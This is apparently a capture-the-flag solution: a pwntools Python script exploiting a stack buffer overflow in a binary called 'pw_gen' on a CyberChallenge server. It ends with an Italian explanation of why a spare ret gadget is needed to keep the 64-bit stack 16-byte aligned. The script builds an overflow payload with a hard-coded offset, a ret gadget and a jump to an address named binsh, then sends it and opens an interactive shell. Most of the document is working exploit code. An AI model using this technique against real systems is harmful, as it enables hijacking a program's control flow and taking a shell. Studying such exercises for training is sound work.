#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template pw_gen
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'pw_gen')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)

binsh = 0x00000000004007A7
offset = 336

# Per riallineare lo stack cerco una return da 8 byte random
rop = ROP(exe)
ret_gadget = rop.find_gadget(['ret'])[0]

payload = flat(
    b"A"*offset + b"A"*8,
    ret_gadget,
    binsh,
)


io = remote("securepw.challs.cyberchallenge.it", 9216)
#io = start()

io.sendlineafter(b"password: ", payload)
#io.send(payload)

io.interactive()

'''
A 64 bit, prima di chiamare qualsiasi funzione, il registro dello stack RSP deve essere allineato a 16 byte, cioè l'indirizzo di memoria deve essere un multiplo di 16, cioè finire con 0.
Devo sempre ricordarmi che quando sfrutto un buffer overflow su un sistema a 64 bit e provo a far partire una shell, la CPU è estremamente schizzinosa sull'allineamento della memoria. La regola d'oro è che lo stack pointer, l'RSP, deve essere un multiplo di sedici byte prima di eseguire funzioni di sistema complesse, altrimenti istruzioni interne iper-veloci come la movaps vanno nel pallone e fanno crashare miseramente il programma. Nel flusso normale delle cose, l'istruzione call legittima scombussola questo allineamento di otto byte, ma il prologo della funzione appena chiamata lo riaggiusta istantaneamente spostandolo di altri otto byte. Il mio problema è che facendo l'exploit non uso la call, ma ci salto dentro di prepotenza sovrascrivendo il ritorno. Facendo così, entro nella funzione con lo stack già perfettamente allineato, ma poi la funzione esegue il suo prologo ignara di tutto, sposta lo stack di quei fatidici otto byte e me lo disallinea, facendomi esplodere l'exploit proprio sul più bello. Per aggirare l'ostacolo, mi basta inserire l'indirizzo di un gadget ret inutile nel mio payload, mettendolo subito prima della funzione che voglio chiamare davvero. Quel ret a vuoto consuma otto byte e mi scombina lo stack di proposito prima di entrare, così quando la funzione bersaglio fa la sua normale routine di inizio e sposta gli altri otto byte, le due azioni si compensano a vicenda, lo stack torna a essere un perfetto multiplo di sedici, il processore è felice e io ottengo finalmente la mia shell.
'''

